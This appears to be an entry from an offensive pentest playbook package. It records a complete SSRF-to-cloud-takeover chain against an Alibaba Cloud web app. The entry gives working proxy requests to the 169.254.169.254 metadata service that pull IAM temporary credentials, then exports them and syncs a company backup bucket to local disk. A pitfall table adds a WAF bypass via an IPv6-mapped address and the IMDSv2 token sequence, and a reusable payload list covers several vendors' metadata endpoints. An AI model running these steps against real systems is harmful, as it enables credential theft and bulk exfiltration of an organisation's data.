# [2026-02] SSRF → cloud metadata → AK/SK → full OSS data dump

## Scenario category
Web pentest / cloud security

## Target overview
Use an SSRF flaw in a web app to reach the cloud metadata service, obtain temporary credentials, and finally exfiltrate the entire OSS bucket.

## Full execution chain

1. Find SSRF in the image proxy endpoint
   ```
   GET /api/proxy?url=http://127.0.0.1:8080 → 200 OK (internal port probe succeeded)
   ```
2. Try to reach cloud metadata
   ```
   GET /api/proxy?url=http://169.254.169.254/latest/meta-data/
   → returns the metadata directory listing
   ```
3. Get the IAM role name
   ```
   GET /api/proxy?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
   → ECS-Role-WebApp
   ```
4. Get temporary credentials
   ```
   GET /api/proxy?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ECS-Role-WebApp
   → AccessKeyId, SecretAccessKey, Token
   ```
5. Enumerate OSS buckets with the credentials
   ```bash
   export AWS_ACCESS_KEY_ID=AKIA...
   export AWS_SECRET_ACCESS_KEY=...
   export AWS_SESSION_TOKEN=...
   aws s3 ls  # or aliyun oss ls
   ```
6. Find a sensitive bucket and exfiltrate its data
   ```bash
   aws s3 sync s3://company-backup ./backup/
   ```

## Pitfall log

| Problem | Cause | Fix | Time spent |
|------|------|---------|------|
| SSRF to 169.254 blocked by WAF | IP blacklist | Bypass with the IPv6 address `[::ffff:169.254.169.254]` | 15min |
| Temporary credentials expire after 1 hour | Short STS Token TTL | Write a script that refreshes the Token automatically | 10min |
| Metadata v2 requires a Token | IMDSv2 protection | PUT to obtain a Token first, then send requests with the Token | 20min |

## Toolchain findings
- Alibaba Cloud and AWS use different metadata paths; try both separately
- IMDSv2 needs two requests (PUT to get the token → GET with the token)
- Some cloud vendors enable IMDSv2 by default, which raises the SSRF difficulty

## Key code/commands

```bash
# IMDSv2 bypass (requires SSRF support for custom Method and Header)
# Step 1: obtain a Token
PUT http://169.254.169.254/latest/api/token
X-aws-ec2-metadata-token-ttl-seconds: 21600

# Step 2: request with the Token
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/
X-aws-ec2-metadata-token: <token>
```

## Reusable patterns/script snippets

```bash
# SSRF cloud metadata quick-detection payload list
PAYLOADS=(
  "http://169.254.169.254/latest/meta-data/"
  "http://169.254.169.254/metadata/v1/"
  "http://100.100.100.200/latest/meta-data/"
  "http://metadata.google.internal/computeMetadata/v1/"
)
```

## Improvement suggestions for this package
- routing.md already has the SSRF/cloud security route ✓
- Suggest adding a cross-vendor cloud metadata path reference table under pentest-tools/references

## Evolution actions
- [ ] Add the cloud metadata path reference table to references

## Environment info
- Target: Alibaba Cloud ECS + OSS
- Web framework: Spring Boot 2.7
- SSRF type: full-echo (Full SSRF)
